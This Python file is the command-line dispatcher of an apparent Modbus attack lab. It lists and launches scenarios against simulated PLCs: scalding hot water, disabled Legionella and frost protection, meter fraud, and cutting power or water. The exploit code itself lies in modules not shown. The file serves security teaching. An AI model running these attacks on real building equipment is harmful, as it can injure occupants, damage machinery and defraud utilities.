"""The bad actor: a CLI of Modbus attack scenarios against the lab PLCs.

Solar inverter:

    python -m pwn_modbus.attacker recon       # fingerprint the exposed device
    python -m pwn_modbus.attacker dump         # read everything (no auth)
    python -m pwn_modbus.attacker killswitch   # turn the inverter off
    python -m pwn_modbus.attacker cap --pct 10 # throttle output to 10%
    python -m pwn_modbus.attacker overvolt     # corrupt a safety setpoint
    python -m pwn_modbus.attacker restore      # reset to safe defaults

Heat pump (defaults to the heat-pump port):

    python -m pwn_modbus.attacker hp-dump              # read all telemetry + setpoints
    python -m pwn_modbus.attacker freeze               # heating off in winter
    python -m pwn_modbus.attacker scald                # dangerously hot tap water
    python -m pwn_modbus.attacker legionella           # tank too cold + cycle off
    python -m pwn_modbus.attacker disable-protection   # frost + Legionella off (silent)
    python -m pwn_modbus.attacker compressor-abuse     # short-cycle / forced max run
    python -m pwn_modbus.attacker hp-restore           # reset to safe defaults

Energy meter (defaults to the meter port):

    python -m pwn_modbus.attacker meter-dump      # read the meter (no auth)
    python -m pwn_modbus.attacker meter-spoof     # fake export via offset -> fool the HEMS
    python -m pwn_modbus.attacker meter-overbill  # corrupt CT ratio -> metering fraud
    python -m pwn_modbus.attacker meter-blackout  # report ~0 power (hide export)
    python -m pwn_modbus.attacker meter-restore   # reset calibration

MVHR ventilation (defaults to the MVHR port):

    python -m pwn_modbus.attacker mvhr-dump       # read the unit (no auth)
    python -m pwn_modbus.attacker mvhr-stop       # ventilation off -> CO2 climbs
    python -m pwn_modbus.attacker mvhr-overspeed  # peg the fans past their rating
    python -m pwn_modbus.attacker mvhr-frost-off  # disable exchanger frost protection
    python -m pwn_modbus.attacker mvhr-restore    # reset to safe defaults

VFD water pump (defaults to the VFD port):

    python -m pwn_modbus.attacker vfd-dump         # read the drive (no auth)
    python -m pwn_modbus.attacker vfd-overpressure # force max frequency -> dead-head the pump
    python -m pwn_modbus.attacker vfd-shortcycle   # zero the min run time -> short-cycle
    python -m pwn_modbus.attacker vfd-stop         # stop the pump (cut the water)
    python -m pwn_modbus.attacker vfd-restore      # reset to safe defaults

UPS (defaults to the UPS port):

    python -m pwn_modbus.attacker ups-dump         # read the UPS (no auth)
    python -m pwn_modbus.attacker ups-kill         # open the output relay -> cut the load
    python -m pwn_modbus.attacker ups-drain        # charger off + self-test -> empty the battery
    python -m pwn_modbus.attacker ups-silence      # mute the alarm (stealth)
    python -m pwn_modbus.attacker ups-restore      # reset to safe defaults

EV charger (defaults to the EV-charger port):

    python -m pwn_modbus.attacker evse-dump        # read the charger (no auth)
    python -m pwn_modbus.attacker evse-overload    # defeat load management -> trip the breaker
    python -m pwn_modbus.attacker evse-throttle    # pin the limit to 6 A -> car charges at a trickle
    python -m pwn_modbus.attacker evse-stop        # clear the enable -> car never charges
    python -m pwn_modbus.attacker evse-restore     # reset to safe defaults

All scenarios target the local, simulated PLCs in this lab. Using them against any
system you do not own and have permission to test is illegal.
"""

from __future__ import annotations

import argparse
import asyncio

from .. import config
from . import (
    evcharger_exploits,
    exploits,
    hp_exploits,
    meter_exploits,
    mvhr_exploits,
    recon,
    ups_exploits,
    vfd_exploits,
)

_HP_SCENARIOS = {
    "hp-dump",
    "freeze",
    "scald",
    "legionella",
    "disable-protection",
    "compressor-abuse",
    "hp-restore",
}
_METER_SCENARIOS = {
    "meter-dump",
    "meter-spoof",
    "meter-overbill",
    "meter-blackout",
    "meter-restore",
}
_MVHR_SCENARIOS = {
    "mvhr-dump",
    "mvhr-stop",
    "mvhr-overspeed",
    "mvhr-frost-off",
    "mvhr-restore",
}
_VFD_SCENARIOS = {
    "vfd-dump",
    "vfd-overpressure",
    "vfd-shortcycle",
    "vfd-stop",
    "vfd-restore",
}
_UPS_SCENARIOS = {
    "ups-dump",
    "ups-kill",
    "ups-drain",
    "ups-silence",
    "ups-restore",
}
_EVSE_SCENARIOS = {
    "evse-dump",
    "evse-overload",
    "evse-throttle",
    "evse-stop",
    "evse-restore",
}


def main() -> None:
    parser = argparse.ArgumentParser(
        prog="pwn-attacker",
        description=__doc__,
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    parser.add_argument(
        "--host",
        default=None,
        help="PLC host (default: solar host, or heat-pump host for hp-* scenarios)",
    )
    parser.add_argument(
        "--port",
        type=int,
        default=None,
        help="Modbus port (default: solar port, or heat-pump port for hp-* scenarios)",
    )
    parser.add_argument("--unit", type=int, default=None, help="Modbus unit id")

    sub = parser.add_subparsers(dest="scenario", required=True)
    # Solar inverter.
    sub.add_parser("recon", help="fingerprint the device over raw Modbus")
    sub.add_parser("dump", help="read all solar telemetry and setpoints")
    sub.add_parser("killswitch", help="disconnect the inverter (Conn=0)")
    p_cap = sub.add_parser("cap", help="throttle output via power limit")
    p_cap.add_argument("--pct", type=float, default=10.0, help="limit %% (default: %(default)s)")
    p_ov = sub.add_parser("overvolt", help="corrupt the over-voltage trip setpoint")
    p_ov.add_argument(
        "--vmax", type=float, default=210.0, help="new trip volts (default: %(default)s)"
    )
    sub.add_parser("restore", help="reset the inverter to safe defaults")
    # Heat pump.
    sub.add_parser("hp-dump", help="read all heat-pump telemetry and setpoints")
    sub.add_parser("freeze", help="turn heating off in winter (OnOff=0, SG blocked)")
    p_sc = sub.add_parser("scald", help="raise the hot-water setpoint to a scalding temperature")
    p_sc.add_argument(
        "--temp", type=float, default=70.0, help="DHW setpoint C (default: %(default)s)"
    )
    p_lg = sub.add_parser(
        "legionella", help="drop DHW temperature and disable the Legionella cycle"
    )
    p_lg.add_argument(
        "--temp", type=float, default=45.0, help="DHW setpoint C (default: %(default)s)"
    )
    sub.add_parser("disable-protection", help="disable frost protection and the Legionella cycle")
    sub.add_parser("compressor-abuse", help="remove cycle protection and force continuous max run")
    sub.add_parser("hp-restore", help="reset the heat pump to safe defaults")
    # Energy meter.
    sub.add_parser("meter-dump", help="read all meter telemetry and calibration")
    p_sp = sub.add_parser("meter-spoof", help="fake constant export via an offset to fool the HEMS")
    p_sp.add_argument(
        "--export-w", type=float, default=8000.0, help="fake export watts (default: %(default)s)"
    )
    p_ob = sub.add_parser("meter-overbill", help="corrupt the CT ratio (metering fraud)")
    p_ob.add_argument(
        "--factor", type=float, default=2.0, help="CT ratio multiplier (default: %(default)s)"
    )
    sub.add_parser("meter-blackout", help="zero the CT ratio so the meter reports ~0 power")
    sub.add_parser("meter-restore", help="reset the meter calibration to x1.000")
    # MVHR ventilation.
    sub.add_parser("mvhr-dump", help="read all MVHR telemetry and controls")
    sub.add_parser("mvhr-stop", help="switch ventilation off so indoor CO2 climbs")
    p_os = sub.add_parser("mvhr-overspeed", help="peg the fans past their rating")
    p_os.add_argument("--level", type=int, default=200, help="fan level %% (default: %(default)s)")
    sub.add_parser("mvhr-frost-off", help="disable the exchanger's frost protection")
    sub.add_parser("mvhr-restore", help="reset the MVHR unit to safe defaults")
    # VFD water pump.
    sub.add_parser("vfd-dump", help="read all VFD telemetry and controls")
    p_op = sub.add_parser("vfd-overpressure", help="force max frequency to dead-head the pump")
    p_op.add_argument(
        "--freq", type=float, default=70.0, help="forced frequency Hz (default: %(default)s)"
    )
    sub.add_parser("vfd-shortcycle", help="zero the minimum run time so the motor short-cycles")
    sub.add_parser("vfd-stop", help="stop the pump (cut the water supply)")
    sub.add_parser("vfd-restore", help="reset the VFD drive to safe defaults")
    # UPS.
    sub.add_parser("ups-dump", help="read all UPS telemetry and controls")
    sub.add_parser("ups-kill", help="open the output relay to cut the protected load")
    sub.add_parser(
        "ups-drain", help="disable the charger and force a self-test to drain the battery"
    )
    sub.add_parser("ups-silence", help="mute the audible alarm")
    sub.add_parser("ups-restore", help="reset the UPS to safe defaults")
    # EV charger.
    sub.add_parser("evse-dump", help="read all EV-charger telemetry and controls")
    sub.add_parser("evse-overload", help="defeat load management and overload the supply")
    p_ev_th = sub.add_parser("evse-throttle", help="pin the current limit to a trickle")
    p_ev_th.add_argument(
        "--amps", type=float, default=6.0, help="forced current limit A (default: %(default)s)"
    )
    sub.add_parser("evse-stop", help="clear the charge enable so the car never charges")
    sub.add_parser("evse-restore", help="reset the EV charger to safe defaults")

    args = parser.parse_args()

    if args.scenario in _HP_SCENARIOS:
        defaults = (config.HEATPUMP_HOST, config.HEATPUMP_PORT, config.HEATPUMP_UNIT_ID)
    elif args.scenario in _METER_SCENARIOS:
        defaults = (config.METER_HOST, config.METER_PORT, config.METER_UNIT_ID)
    elif args.scenario in _MVHR_SCENARIOS:
        defaults = (config.MVHR_HOST, config.MVHR_PORT, config.MVHR_UNIT_ID)
    elif args.scenario in _VFD_SCENARIOS:
        defaults = (config.VFD_HOST, config.VFD_PORT, config.VFD_UNIT_ID)
    elif args.scenario in _UPS_SCENARIOS:
        defaults = (config.UPS_HOST, config.UPS_PORT, config.UPS_UNIT_ID)
    elif args.scenario in _EVSE_SCENARIOS:
        defaults = (config.EVCHARGER_HOST, config.EVCHARGER_PORT, config.EVCHARGER_UNIT_ID)
    else:
        defaults = (config.PLC_HOST, config.PLC_PORT, config.PLC_UNIT_ID)
    host = args.host if args.host is not None else defaults[0]
    port = args.port if args.port is not None else defaults[1]
    unit = args.unit if args.unit is not None else defaults[2]

    if args.scenario == "recon":
        recon.run(host, port, unit)
        return

    coro = {
        "dump": lambda: exploits.dump(host, port, unit),
        "killswitch": lambda: exploits.killswitch(host, port, unit),
        "cap": lambda: exploits.cap(host, port, unit, args.pct),
        "overvolt": lambda: exploits.overvolt(host, port, unit, args.vmax),
        "restore": lambda: exploits.restore(host, port, unit),
        "hp-dump": lambda: hp_exploits.dump(host, port, unit),
        "freeze": lambda: hp_exploits.freeze(host, port, unit),
        "scald": lambda: hp_exploits.scald(host, port, unit, args.temp),
        "legionella": lambda: hp_exploits.legionella(host, port, unit, args.temp),
        "disable-protection": lambda: hp_exploits.disable_protection(host, port, unit),
        "compressor-abuse": lambda: hp_exploits.compressor_abuse(host, port, unit),
        "hp-restore": lambda: hp_exploits.restore(host, port, unit),
        "meter-dump": lambda: meter_exploits.dump(host, port, unit),
        "meter-spoof": lambda: meter_exploits.spoof(host, port, unit, args.export_w),
        "meter-overbill": lambda: meter_exploits.overbill(host, port, unit, args.factor),
        "meter-blackout": lambda: meter_exploits.blackout(host, port, unit),
        "meter-restore": lambda: meter_exploits.restore(host, port, unit),
        "mvhr-dump": lambda: mvhr_exploits.dump(host, port, unit),
        "mvhr-stop": lambda: mvhr_exploits.stop(host, port, unit),
        "mvhr-overspeed": lambda: mvhr_exploits.overspeed(host, port, unit, args.level),
        "mvhr-frost-off": lambda: mvhr_exploits.frost_off(host, port, unit),
        "mvhr-restore": lambda: mvhr_exploits.restore(host, port, unit),
        "vfd-dump": lambda: vfd_exploits.dump(host, port, unit),
        "vfd-overpressure": lambda: vfd_exploits.overpressure(host, port, unit, args.freq),
        "vfd-shortcycle": lambda: vfd_exploits.shortcycle(host, port, unit),
        "vfd-stop": lambda: vfd_exploits.stop(host, port, unit),
        "vfd-restore": lambda: vfd_exploits.restore(host, port, unit),
        "ups-dump": lambda: ups_exploits.dump(host, port, unit),
        "ups-kill": lambda: ups_exploits.kill(host, port, unit),
        "ups-drain": lambda: ups_exploits.drain(host, port, unit),
        "ups-silence": lambda: ups_exploits.silence(host, port, unit),
        "ups-restore": lambda: ups_exploits.restore(host, port, unit),
        "evse-dump": lambda: evcharger_exploits.dump(host, port, unit),
        "evse-overload": lambda: evcharger_exploits.overload(host, port, unit),
        "evse-throttle": lambda: evcharger_exploits.throttle(host, port, unit, args.amps),
        "evse-stop": lambda: evcharger_exploits.stop(host, port, unit),
        "evse-restore": lambda: evcharger_exploits.restore(host, port, unit),
    }[args.scenario]
    asyncio.run(coro())


if __name__ == "__main__":
    main()
